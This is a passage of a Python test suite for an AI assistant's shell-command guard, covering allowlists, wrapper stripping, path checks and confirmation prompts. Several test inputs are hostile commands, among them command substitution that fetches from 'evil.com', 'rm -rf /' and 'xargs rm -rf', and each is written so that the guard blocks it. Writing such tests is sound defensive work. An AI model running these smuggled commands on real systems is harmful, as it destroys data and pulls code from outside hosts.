        assert _is_safe_env_assignment("FOO=bar") is True

    def test_empty_value(self):
        assert _is_safe_env_assignment("FOO=") is True

    def test_not_assignment(self):
        assert _is_safe_env_assignment("ls") is False

    def test_command_substitution_dollar_paren(self):
        assert _is_safe_env_assignment("FOO=$(curl evil.com)") is False

    def test_command_substitution_backtick(self):
        assert _is_safe_env_assignment("FOO=`rm -rf /`") is False

    def test_brace_expansion(self):
        assert _is_safe_env_assignment("FOO=${BAR}") is False

    def test_quoted_value(self):
        assert _is_safe_env_assignment('FOO="hello world"') is True

    def test_quoted_value_with_substitution(self):
        assert _is_safe_env_assignment('FOO="$(cmd)"') is False

    def test_arithmetic_expansion_is_safe(self):
        assert _is_safe_env_assignment("errors=$((errors + 1))") is True

    def test_arithmetic_expansion_with_nested_cmd_is_unsafe(self):
        assert _is_safe_env_assignment("FOO=$(($(evil)))") is False


class TestExtractCommandNames:
    """Tests for extract_command_names()"""

    def test_simple_command(self):
        assert extract_command_names("ls /tmp") == ["ls"]

    def test_full_path(self):
        assert extract_command_names("/usr/bin/ls /tmp") == ["/usr/bin/ls"]

    def test_home_relative_path(self):
        assert extract_command_names("~/bin/tool --flag") == ["~/bin/tool"]

    def test_relative_path(self):
        assert extract_command_names("./scripts/run.sh") == ["./scripts/run.sh"]

    def test_comment_only(self):
        assert extract_command_names("# this is a comment") == []

    def test_inline_comment_stripped(self):
        result = extract_command_names("ls /tmp # list files")
        assert result == ["ls"]
        assert "#" not in result

    def test_env_var_prefix(self):
        result = extract_command_names("FOO=bar curl http://example.com")
        assert result == ["curl"]

    def test_multiple_env_vars(self):
        result = extract_command_names("FOO=bar BAZ=qux some_cmd arg")
        assert result == ["some_cmd"]

    def test_env_var_only(self):
        result = extract_command_names("FOO=bar")
        assert result == []

    def test_env_var_with_command_substitution(self):
        result = extract_command_names("FOO=$(curl evil.com) ls")
        assert len(result) > 0
        # Should contain something that forces approval (not just "ls")
        non_builtin = [n for n in result if n not in SHELL_BUILTINS]
        assert len(non_builtin) > 0

    def test_env_var_with_cmd_sub_extracts_command(self):
        result = extract_command_names("FOO=$(evil) real_cmd arg")
        assert "real_cmd" in result

    def test_compound_and(self):
        result = extract_command_names("ls && curl http://example.com")
        assert "ls" in result
        assert "curl" in result

    def test_compound_pipe(self):
        result = extract_command_names("cat file | grep pattern")
        assert "cat" in result
        assert "grep" in result

    def test_compound_semicolon(self):
        result = extract_command_names("ls; pwd")
        assert "ls" in result
        assert "pwd" in result

    def test_builtin_only(self):
        result = extract_command_names("cd /tmp && echo hello")
        assert all(n in SHELL_BUILTINS for n in result)

    def test_mixed_builtin_and_external(self):
        result = extract_command_names("cd /tmp && curl http://example.com")
        assert "cd" in result
        assert "curl" in result

    def test_timeout_wrapper_extracts_inner_command(self):
        result = extract_command_names("timeout 30 head -n 100 file")
        assert "head" in result
        assert "timeout" not in result

    def test_nice_wrapper_extracts_inner_command(self):
        result = extract_command_names("nice -n 10 grep pattern file")
        assert "grep" in result
        assert "nice" not in result

    def test_stdbuf_wrapper_extracts_inner_command(self):
        result = extract_command_names("stdbuf -oL grep pattern")
        assert "grep" in result
        assert "stdbuf" not in result

    def test_nested_wrappers_extract_inner_command(self):
        result = extract_command_names("env timeout 30 head -n 100 file")
        assert "head" in result
        assert "env" not in result
        assert "timeout" not in result

    def test_xargs_wrapper_extracts_inner_command(self):
        result = extract_command_names("find . | xargs grep pattern")
        assert "grep" in result
        assert "xargs" not in result

    def test_xargs_replace_flag_extracts_inner_command(self):
        # -I {} takes a separate, non-numeric argument that must not be read as the command.
        result = extract_command_names("find . | xargs -I {} grep {} file")
        assert "grep" in result
        assert "xargs" not in result
        assert "{}" not in result

    def test_xargs_numeric_flags_extract_inner_command(self):
        result = extract_command_names("find . | xargs -0 -n 1 grep pattern")
        assert "grep" in result
        assert "xargs" not in result


# --- Integration tests for smart parsing with execute_command ---


@pytest.mark.asyncio
async def test_shell_builtins_auto_allowed():
    """Shell builtins run without prompt or allowlist"""
    config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["ls"], allowed_paths=[])
    tools = FilesystemTools(config, load_user_config=False)

    callback_called = False

    async def track_callback(command: str) -> bool:
        nonlocal callback_called
        callback_called = True
        return True

    tools.confirmation_callback = track_callback

    result = await tools.execute_tool("execute_command", {"command": "cd /tmp"})
    assert not callback_called
    assert "not allowed" not in result.lower()


@pytest.mark.asyncio
async def test_echo_builtin_auto_allowed():
    """echo is a builtin and runs without prompt"""
    config = AiAssistConfig(anthropic_api_key="test", allowed_commands=[])
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("execute_command", {"command": "echo hello"})
    assert "not allowed" not in result.lower()
    assert "hello" in result


@pytest.mark.asyncio
async def test_comment_command_allowed():
    """Comment-only commands are allowed (they're no-ops)"""
    config = AiAssistConfig(anthropic_api_key="test", allowed_commands=[])
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("execute_command", {"command": "# this is a comment"})
    assert "not allowed" not in result.lower()


@pytest.mark.asyncio
async def test_xargs_allows_allowed_inner_command():
    """xargs is a transparent wrapper: `xargs grep` is allowed when grep is."""
    config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["grep", "find"])
    tools = FilesystemTools(config, load_user_config=False)
    cmd = "find . | xargs -I {} grep foo {}"
    assert await tools._check_command_allowed(extract_command_names(cmd), cmd) is None


@pytest.mark.asyncio
async def test_xargs_rejects_disallowed_inner_command():
    """xargs does not launder a disallowed command: `xargs rm` is still rejected."""
    config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["grep", "find"])
    tools = FilesystemTools(config, load_user_config=False)
    cmd = "find . | xargs rm -rf"
    err = await tools._check_command_allowed(extract_command_names(cmd), cmd)
    assert err is not None
    assert "rm" in err


@pytest.mark.asyncio
async def test_env_var_prefix_checks_actual_command(tmp_path, monkeypatch):
    """Env var prefix is skipped, actual command is checked"""
    monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
    config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["ls"])
    tools = FilesystemTools(config, load_user_config=False)

    # curl is not in allowlist — should be blocked
    result = await tools.execute_tool("execute_command", {"command": "FOO=bar curl http://example.com"})
    assert "not allowed" in result.lower() or "not in the allowed" in result.lower()


@pytest.mark.asyncio
async def test_env_var_injection_detected():
    """Env vars with command substitution are NOT skipped"""
    config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["ls"])
    tools = FilesystemTools(config, load_user_config=False)

    # FOO=$(curl evil.com) contains command substitution — should trigger check
    result = await tools.execute_tool("execute_command", {"command": "FOO=$(curl evil.com) ls"})
    assert "not allowed" in result.lower() or "not in the allowed" in result.lower()


@pytest.mark.asyncio
async def test_compound_command_checks_all(tmp_path, monkeypatch):
    """Compound commands check all commands, not just the first"""
    monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
    config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["ls"])
    tools = FilesystemTools(config, load_user_config=False)

    # ls is allowed but curl is not
    result = await tools.execute_tool("execute_command", {"command": "ls && curl http://example.com"})
    assert "not allowed" in result.lower() or "not in the allowed" in result.lower()


@pytest.mark.asyncio
async def test_pipe_checks_all_commands():
    """Pipe commands check all commands"""
    config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["cat"])
    tools = FilesystemTools(config, load_user_config=False)

    # cat is allowed but unknown_cmd is not
    result = await tools.execute_tool("execute_command", {"command": "cat /dev/null | unknown_cmd"})
    assert "not allowed" in result.lower() or "not in the allowed" in result.lower()


@pytest.mark.asyncio
async def test_all_builtin_compound_allowed():
    """Compound commands with only builtins are auto-allowed"""
    config = AiAssistConfig(anthropic_api_key="test", allowed_commands=[], allowed_paths=[])
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("execute_command", {"command": "cd /tmp && echo hello && pwd"})
    assert "not allowed" not in result.lower()


def test_subshell_parentheses_stripped():
    """Subshell parentheses are stripped from command names"""
    assert extract_command_names("(git clone repo)") == ["git"]
    assert extract_command_names("ls /foo || (git clone repo && echo done)") == ["ls", "git", "echo"]


# --- Phase 11: Command argument path validation (cd, find, python) ---


class TestExtractCommandArgumentPaths:
    """Tests for _extract_command_argument_paths()"""

    def test_cd_simple(self):
        result = _extract_command_argument_paths("cd /etc")
        assert ("cd", "/etc") in result

    def test_cd_home(self):
        result = _extract_command_argument_paths("cd ~")
        assert ("cd", "~") in result

    def test_cd_no_arg(self):
        result = _extract_command_argument_paths("cd")
        assert result == []

    def test_cd_dash(self):
        """cd - means previous directory, can't validate"""
        result = _extract_command_argument_paths("cd -")
        assert result == []

    def test_cd_in_compound(self):
        result = _extract_command_argument_paths("cd /etc && cat passwd")
        assert ("cd", "/etc") in result

    def test_find_with_path(self):
        result = _extract_command_argument_paths("find /usr -name '*.log'")
        assert ("find", "/usr") in result

    def test_find_multiple_paths(self):
        result = _extract_command_argument_paths("find /usr /var -name '*.log'")
        assert ("find", "/usr") in result
        assert ("find", "/var") in result

    def test_find_no_path(self):
        """find without explicit path, no paths to validate"""
        result = _extract_command_argument_paths("find -name '*.txt'")
        assert not any(r[0] == "find" for r in result)

    def test_find_dot_path(self):
        result = _extract_command_argument_paths("find . -name '*.txt'")
        assert ("find", ".") in result

    def test_find_exec_flagged_dangerous(self):
        """find -exec (and friends) must be flagged so validation can reject them"""
        for primary in ("-exec", "-execdir", "-ok", "-okdir", "-delete", "-fprintf"):
            result = _extract_command_argument_paths(f"find /tmp -maxdepth 0 {primary} sh -c 'x' {{}} +")
            assert ("find", "<dangerous-find>") in result, primary

    def test_find_without_dangerous_primary_not_flagged(self):
        result = _extract_command_argument_paths("find /tmp -type f -name '*.log'")
        assert ("find", "<dangerous-find>") not in result

    def test_python_script(self):
        result = _extract_command_argument_paths("python3 /tmp/script.py")
        assert ("python3", "<script:/tmp/script.py>") in result

    def test_python_script_with_args(self):
        result = _extract_command_argument_paths("python script.py --verbose")
        assert ("python", "<script:script.py>") in result

    def test_python_c_flag(self):
        result = _extract_command_argument_paths("python3 -c 'print(1)'")
        assert ("python3", "<inline-code>") in result

    def test_python_m_flag(self):
        """python -m runs a module's code: reported like inline code"""
        result = _extract_command_argument_paths("python3 -m pytest")
        assert result == [("python3", "<module:pytest>")]

    def test_python_no_args(self):
        result = _extract_command_argument_paths("python3")
        assert ("python3", "<interactive>") in result

    def test_python_stdin(self):
        result = _extract_command_argument_paths("python3 -")
        assert ("python3", "<stdin>") in result

    def test_no_special_commands(self):
        result = _extract_command_argument_paths("grep pattern file.txt")
        assert result == []

    def test_mixed_commands(self):
        result = _extract_command_argument_paths("cd /etc && find /var -name '*.log'")
        assert ("cd", "/etc") in result
        assert ("find", "/var") in result

    def test_find_dot_after_cd(self):
        """find . after cd should resolve . against the cd target, not process CWD"""
        result = _extract_command_argument_paths("cd /tmp/workdir && find . -type d")
        assert ("find", "/tmp/workdir") in result

    def test_find_relative_after_cd(self):
        """find with relative path after cd resolves against cd target"""
        result = _extract_command_argument_paths("cd /tmp/foo && find subdir -name '*.txt'")
        assert ("find", "/tmp/foo/subdir") in result

    def test_find_absolute_after_cd_unchanged(self):
        """find with absolute path after cd stays absolute"""
        result = _extract_command_argument_paths("cd /tmp/foo && find /var -name '*.log'")
        assert ("find", "/var") in result

    def test_find_dot_without_cd(self):
        """find . without preceding cd is returned as-is"""
        result = _extract_command_argument_paths("find . -name '*.txt'")
        assert ("find", ".") in result

    def test_python_with_option_flags(self):
        result = _extract_command_argument_paths("python3 -u script.py")
        assert ("python3", "<script:script.py>") in result


# --- Integration tests for command argument path validation ---


@pytest.mark.asyncio
async def test_cd_blocked_path(tmp_path):
    """cd to a path outside allowed directories is blocked"""
    allowed_dir = tmp_path / "allowed"
    allowed_dir.mkdir()

    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_paths=[str(allowed_dir)],
    )
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("execute_command", {"command": "cd /etc"})
    assert "not allowed" in result.lower() or "outside allowed" in result.lower()


@pytest.mark.asyncio
async def test_cd_allowed_path(tmp_path):
    """cd to an allowed path succeeds"""
    allowed_dir = tmp_path / "allowed"
    allowed_dir.mkdir()

    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_paths=[str(allowed_dir)],
    )
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("execute_command", {"command": f"cd {allowed_dir}"})
    assert "not allowed" not in result.lower()
    assert "outside allowed" not in result.lower()


@pytest.mark.asyncio
async def test_find_blocked_path(tmp_path):
    """find in a path outside allowed directories is blocked"""
    allowed_dir = tmp_path / "allowed"
    allowed_dir.mkdir()

    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_paths=[str(allowed_dir)],
    )
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("execute_command", {"command": "find /etc -name '*.conf'"})
    assert "not allowed" in result.lower() or "outside allowed" in result.lower()


@pytest.mark.asyncio
async def test_find_allowed_path(tmp_path):
    """find in an allowed path succeeds"""
    allowed_dir = tmp_path / "allowed"
    allowed_dir.mkdir()

    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_paths=[str(allowed_dir)],
    )
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("execute_command", {"command": f"find {allowed_dir} -name '*.txt'"})
    assert "not allowed" not in result.lower()
    assert "outside allowed" not in result.lower()


@pytest.mark.asyncio
async def test_python_script_blocked_path(tmp_path):
    """python with script outside allowed paths is blocked (when python is in allowlist)"""
    allowed_dir = tmp_path / "allowed"
    allowed_dir.mkdir()

    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_commands=["python3"],
        allowed_paths=[str(allowed_dir)],
    )
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("execute_command", {"command": "python3 /etc/script.py"})
    assert "not allowed" in result.lower() or "outside allowed" in result.lower()


@pytest.mark.asyncio
async def test_python_script_allowed_path(tmp_path):
    """python with script in allowed paths succeeds"""
    allowed_dir = tmp_path / "allowed"
    allowed_dir.mkdir()
    script = allowed_dir / "test.py"
    script.write_text("print('ok')")

    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_commands=["python3"],
        allowed_paths=[str(allowed_dir)],
    )
    tools = FilesystemTools(config, load_user_config=False)

    # Running a script is arbitrary code: it needs confirmation even inside an allowed path.
    async def approve(_desc):
        return True

    tools.confirmation_callback = approve
    result = await tools.execute_tool("execute_command", {"command": f"python3 {script}"})
    assert "ok" in result


@pytest.mark.asyncio
async def test_python_c_denied_non_interactive_even_when_python_allowlisted(tmp_path):
    """A bare python3 allowlist entry is NOT enough to run -c non-interactively."""
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_commands=["python3"],
        allowed_paths=[str(tmp_path)],
    )
    tools = FilesystemTools(config, load_user_config=False)
    # No confirmation_callback set = non-interactive

    result = await tools.execute_tool("execute_command", {"command": "python3 -c 'print(1)'"})
    assert result.startswith("Error")
    assert "not allowed in non-interactive" in result


@pytest.mark.asyncio
async def test_python_c_blocked_in_non_interactive_when_not_allowlisted(tmp_path, monkeypatch):
    """python -c is blocked in non-interactive mode when python is NOT in allowlist"""
    monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_commands=["gog"],
        allowed_paths=[str(tmp_path)],
    )
    tools = FilesystemTools(config, load_user_config=False)
    # No confirmation_callback set = non-interactive

    result = await tools.execute_tool("execute_command", {"command": "python3 -c 'print(1)'"})
    assert "not allowed" in result.lower() or "not in the allowed" in result.lower()


@pytest.mark.asyncio
async def test_python_c_prompts_in_interactive(tmp_path):
    """python -c requires confirmation in interactive mode when python is in allowlist"""
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_commands=["python3"],
        allowed_paths=[str(tmp_path)],
    )
    tools = FilesystemTools(config, load_user_config=False)

    callback_called = False

    async def mock_callback(command: str) -> bool:
        nonlocal callback_called
        callback_called = True
        return True

    tools.confirmation_callback = mock_callback

    await tools.execute_tool("execute_command", {"command": "python3 -c 'print(1)'"})
    assert callback_called


@pytest.mark.asyncio
async def test_python_interactive_blocked_in_non_interactive(tmp_path):
    """python without args (interactive mode) is blocked when python is in allowlist"""
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_commands=["python3"],
        allowed_paths=[str(tmp_path)],
    )
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("execute_command", {"command": "python3"})
    assert "not allowed" in result.lower() or "interactive" in result.lower()


@pytest.mark.asyncio
async def test_cd_no_path_restriction_allows_all(tmp_path):
    """When allowed_paths is empty, cd to any path is allowed"""
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_paths=[],
    )
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("execute_command", {"command": "cd /etc"})
    assert "not allowed" not in result.lower()
    assert "outside allowed" not in result.lower()


@pytest.mark.asyncio
async def test_find_no_path_restriction_allows_all(tmp_path):
    """When allowed_paths is empty, find in any path is allowed"""
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_paths=[],
    )
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("execute_command", {"command": "find /etc -maxdepth 0 -name '*.conf'"})
    assert "not allowed" not in result.lower()
    assert "outside allowed" not in result.lower()


@pytest.mark.asyncio
async def test_python_not_in_allowlist_skips_arg_check():
    """When python is not in allowlist and user confirms, no double-prompting for -c"""
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)

    confirm_count = 0

    async def count_callback(command: str) -> bool:
        nonlocal confirm_count
        confirm_count += 1
        return True

    tools.confirmation_callback = count_callback

    await tools.execute_tool("execute_command", {"command": "python3 -c 'print(1)'"})
    # Should only prompt once (for the command allowlist), not twice
    assert confirm_count == 1


@pytest.mark.asyncio
async def test_cd_path_traversal_blocked(tmp_path):
    """cd with path traversal is resolved and blocked"""
    allowed_dir = tmp_path / "allowed"
    allowed_dir.mkdir()

    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_paths=[str(allowed_dir)],
    )
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("execute_command", {"command": f"cd {allowed_dir}/../../etc"})
    assert "not allowed" in result.lower() or "outside allowed" in result.lower()


# --- Prefix-based allowlist tests ---


class TestComputeAllowlistPrefix:
    """Tests for compute_allowlist_prefix()"""

    def test_git_subcommand(self):
        assert compute_allowlist_prefix("git status --short") == "git status"

    def test_python_script(self):
        assert compute_allowlist_prefix("python3 scripts/check.py --verbose") == "python3 scripts/check.py"

    def test_python_inline_code(self):
        assert compute_allowlist_prefix('python3 -c "import os"') == "python3"

    def test_bash_inline_code(self):
        assert compute_allowlist_prefix('bash -c "echo hello"') == "bash"

    def test_sudo_preserved(self):
        assert compute_allowlist_prefix("sudo git status") == "sudo git status"

    def test_env_stripped(self):
        assert compute_allowlist_prefix("env FOO=bar git diff") == "git diff"

    def test_simple_command(self):
        assert compute_allowlist_prefix("ls -la /tmp") == "ls /tmp"

    def test_subcommand_tool(self):
        assert compute_allowlist_prefix("tvly search foo bar") == "tvly search"

    def test_grep(self):
        assert compute_allowlist_prefix("grep -r pattern .") == "grep pattern"

    def test_nohup_stripped(self):
        assert compute_allowlist_prefix("nohup python3 scripts/run.py") == "python3 scripts/run.py"

    def test_sudo_with_flags(self):
        assert compute_allowlist_prefix("sudo -u user git push") == "sudo git push"

    def test_for_loop_returns_none(self):
        assert compute_allowlist_prefix("for i in 1 2 3; do echo hi; done") is None

    def test_echo_returns_none(self):
        assert compute_allowlist_prefix("echo hello") is None

    def test_empty_returns_none(self):
        assert compute_allowlist_prefix("") is None

    def test_env_only_returns_none(self):
        assert compute_allowlist_prefix("FOO=bar") is None

    def test_full_path_preserved(self):
        assert compute_allowlist_prefix("/usr/bin/ls -la /tmp") == "/usr/bin/ls /tmp"

    def test_home_relative_path_preserved(self):
        assert compute_allowlist_prefix("~/bin/tool --flag arg") == "~/bin/tool arg"

    def test_redirect_stripped(self):
        assert compute_allowlist_prefix("./script.sh 2>&1") == "./script.sh"

    def test_redirect_stdout(self):
        assert compute_allowlist_prefix("git status > /tmp/out") == "git status"

    def test_redirect_append(self):
        assert compute_allowlist_prefix("cmd >> /tmp/log") == "cmd"

    def test_redirect_input(self):
        assert compute_allowlist_prefix("cmd < /tmp/input") == "cmd"


class TestComputeAllowlistPrefixes:
    """Tests for compute_allowlist_prefixes() — multi-segment support"""

    def test_cd_then_script(self):
        assert compute_allowlist_prefixes("cd /tmp && ./script.sh") == ["./script.sh"]

    def test_cd_then_git(self):
        assert compute_allowlist_prefixes("cd /path && git status") == ["git status"]

    def test_multiple_cd_then_command(self):
        assert compute_allowlist_prefixes("cd /a && cd /b && curl http://example.com") == ["curl http://example.com"]

    def test_two_non_builtin_commands(self):
        assert compute_allowlist_prefixes("git status && curl http://example.com") == [
            "git status",
            "curl http://example.com",
        ]

    def test_all_builtins(self):
        assert compute_allowlist_prefixes("cd /tmp && echo hello") == []

    def test_cd_only(self):
        assert compute_allowlist_prefixes("cd /tmp") == []

    def test_empty(self):
        assert compute_allowlist_prefixes("") == []

    def test_single_command(self):
        assert compute_allowlist_prefixes("git status --short") == ["git status"]

    def test_compute_allowlist_prefix_delegates(self):
        """compute_allowlist_prefix returns first prefix from compound command"""
        assert compute_allowlist_prefix("cd /tmp && ./script.sh") == "./script.sh"
        assert compute_allowlist_prefix("cd /tmp && echo hello") is None


@pytest.mark.asyncio
async def test_compound_cd_validates_path_per_segment(tmp_path, monkeypatch):
    """cd path in compound commands is validated via path_confirmation_callback"""
    monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_commands=["grep"],
        allowed_paths=[str(tmp_path)],
    )
    tools = FilesystemTools(config, load_user_config=False)

    prompts = []

    async def track_path_callback(description: str) -> bool:
        prompts.append(("path", description))
        return True

    async def track_cmd_callback(command: str) -> bool:
        prompts.append(("cmd", command))
        return True

    tools.path_confirmation_callback = track_path_callback
    tools.confirmation_callback = track_cmd_callback

    # cd to a path outside allowed dirs + a non-allowed command
    await tools.execute_tool(
        "execute_command",
        {"command": "cd /some/outside/path && unknown_cmd arg"},
    )

    # Should have prompted for the path and the command separately
    path_prompts = [p for p in prompts if p[0] == "path"]
    cmd_prompts = [p for p in prompts if p[0] == "cmd"]
    assert len(path_prompts) == 1
    assert "/some/outside/path" in path_prompts[0][1]
    assert len(cmd_prompts) == 1
    assert "unknown_cmd" in cmd_prompts[0][1]


@pytest.mark.asyncio
async def test_path_prompt_includes_triggering_command(tmp_path, monkeypatch):
    """A path prompt from a shell command shows the command as the reason."""
    monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_commands=["find"],
        allowed_paths=[str(tmp_path)],
    )
    tools = FilesystemTools(config, load_user_config=False)

    descriptions = []

    async def track_path_callback(description: str) -> bool:
        descriptions.append(description)
        return True

    tools.path_confirmation_callback = track_path_callback

    command = "find /some/outside/path -name data.txt"
    await tools.execute_tool("execute_command", {"command": command})

    assert len(descriptions) == 1
    # First line is still the parseable "Access path: ..." (used by the
    # "always" branch); the reason line explains why the path was needed.
    first_line, _, rest = descriptions[0].partition("\n")
    assert first_line.startswith("Access path: ")
    assert "/some/outside/path" in first_line
    assert command in rest


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "interpreter_command",
    [
        "sed -n '/def alpha/,/^def /p' {notes} | head -60",
        "sed -n -e '/def alpha/,/^def /p' {notes}",
        "sed 's/x/y/' {notes}",
        "sed -f {prog} {notes}",
    ],
)
async def test_interpreter_inline_program_is_not_asked_as_a_path(tmp_path, monkeypatch, interpreter_command):
    """A sed range expression or an interpreter's program file is code, not a
    path — even when it starts with '/' and looks exactly like an absolute
    path. Only the command's file operands are path-checked (here: everything
    is allowed, so no prompt at all)."""
    monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
    notes = tmp_path / "notes.txt"
    notes.write_text("data\n")
    prog = tmp_path / "strip.sed"
    prog.write_text("s/x/y/\n")
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_commands=["sed", "awk", "perl", "head"],
        allowed_paths=[str(tmp_path)],
    )
    tools = FilesystemTools(config, load_user_config=False)

    prompts = []

    async def track_path_callback(description: str) -> bool:
        prompts.append(description)
        return True

    tools.path_confirmation_callback = track_path_callback

    result = await tools.execute_tool(
        "execute_command", {"command": interpreter_command.format(notes=notes, prog=prog)}
    )

    assert prompts == []
    assert "Exit code: 0" in result, result


@pytest.mark.asyncio
async def test_interpreter_file_operand_is_still_path_checked(tmp_path, monkeypatch):
    """Skipping the program must not skip the files: an operand outside the
    allowed paths still prompts, and the prompted path names it — not the program."""
    monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
    notes = tmp_path / "notes.txt"
    notes.write_text("data\n")
    allowed = tmp_path / "allowed"
    allowed.mkdir()
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_commands=["sed"],
        allowed_paths=[str(allowed)],
    )
    tools = FilesystemTools(config, load_user_config=False)

    prompts = []

    async def track_path_callback(description: str) -> bool:
        prompts.append(description)
        return True

    tools.path_confirmation_callback = track_path_callback

    await tools.execute_tool("execute_command", {"command": "sed -n '/def x/,/^def /p' " + str(notes)})

    assert len(prompts) == 1, prompts
    first_line = prompts[0].split("\n", 1)[0]
    assert str(notes) in first_line
    assert "/def x" not in first_line


@pytest.mark.asyncio
async def test_compound_cd_allowed_path_skips_prompt(tmp_path, monkeypatch):
    """cd to an already-allowed path doesn't prompt"""
    monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_commands=["grep"],
        allowed_paths=["/tmp"],
    )
    tools = FilesystemTools(config, load_user_config=False)

    prompts = []

    async def track_path_callback(description: str) -> bool:
        prompts.append(("path", description))
        return True

    async def track_cmd_callback(command: str) -> bool:
        prompts.append(("cmd", command))
        return True

    tools.path_confirmation_callback = track_path_callback
    tools.confirmation_callback = track_cmd_callback

    await tools.execute_tool(
        "execute_command",
        {"command": "cd /tmp && grep pattern file"},
    )

    # No path prompt (path is allowed), no cmd prompt (grep is allowed)
    assert len(prompts) == 0


class TestShellKeywordsInBuiltins:
    """Shell flow-control keywords should be in SHELL_BUILTINS"""

    def test_for_loop_keywords(self):
        for kw in ("for", "do", "done", "in"):
            assert kw in SHELL_BUILTINS, f"{kw} should be a shell builtin"

    def test_conditional_keywords(self):
        for kw in ("if", "then", "else", "elif", "fi"):
            assert kw in SHELL_BUILTINS, f"{kw} should be a shell builtin"

    def test_loop_keywords(self):
        for kw in ("while", "until", "case", "esac"):
            assert kw in SHELL_BUILTINS, f"{kw} should be a shell builtin"

    def test_extract_for_loop_only_builtins(self):
        result = extract_command_names("for i in 1 2 3; do echo hi; done")
        assert all(n in SHELL_BUILTINS for n in result)


class TestWrapperConstants:
    """Wrapper command sets are properly defined"""

    def test_transparent_wrappers(self):
        for cmd in ("env", "nohup", "nice", "timeout", "stdbuf", "script"):
            assert cmd in TRANSPARENT_WRAPPERS

    def test_privilege_wrappers(self):
        for cmd in ("sudo", "su", "doas"):
            assert cmd in PRIVILEGE_WRAPPERS

    def test_no_overlap(self):
        assert not TRANSPARENT_WRAPPERS & PRIVILEGE_WRAPPERS


class TestPrefixMatching:
    """Tests for prefix-based command matching"""

    @pytest.mark.asyncio
    async def test_git_status_allowed_blocks_git_push(self):
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["git status"])
        tools = FilesystemTools(config, load_user_config=False)
        assert not tools._is_command_prefix_allowed("git status --short")
        assert tools._is_command_prefix_allowed("git push origin main")

    @pytest.mark.asyncio
    async def test_python_script_allowed_blocks_python_c(self):
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["python3 scripts/check.py"])
        tools = FilesystemTools(config, load_user_config=False)
        assert not tools._is_command_prefix_allowed("python3 scripts/check.py --verbose")
        assert tools._is_command_prefix_allowed('python3 -c "import os"')

    @pytest.mark.asyncio
    async def test_sudo_not_matched_by_bare_command(self):
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["git status"])
        tools = FilesystemTools(config, load_user_config=False)
        assert tools._is_command_prefix_allowed("sudo git status")

    @pytest.mark.asyncio
    async def test_sudo_entry_matches_sudo_command(self):
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["sudo git status"])
        tools = FilesystemTools(config, load_user_config=False)
        assert not tools._is_command_prefix_allowed("sudo git status --short")

    @pytest.mark.asyncio
    async def test_env_wrapper_stripped(self):
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["git diff"])
        tools = FilesystemTools(config, load_user_config=False)
        assert not tools._is_command_prefix_allowed("env FOO=bar git diff HEAD")

    @pytest.mark.asyncio
    async def test_backward_compat_bare_command(self):
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["git"])
        tools = FilesystemTools(config, load_user_config=False)
        assert not tools._is_command_prefix_allowed("git push origin main")
        assert not tools._is_command_prefix_allowed("git status")

    @pytest.mark.asyncio
    async def test_pipeline_all_segments_checked(self):
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["cat", "grep"])
        tools = FilesystemTools(config, load_user_config=False)
        assert not tools._is_command_prefix_allowed("cat file.txt | grep pattern")

    @pytest.mark.asyncio
    async def test_pipeline_blocks_if_any_segment_fails(self):
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["cat"])
        tools = FilesystemTools(config, load_user_config=False)
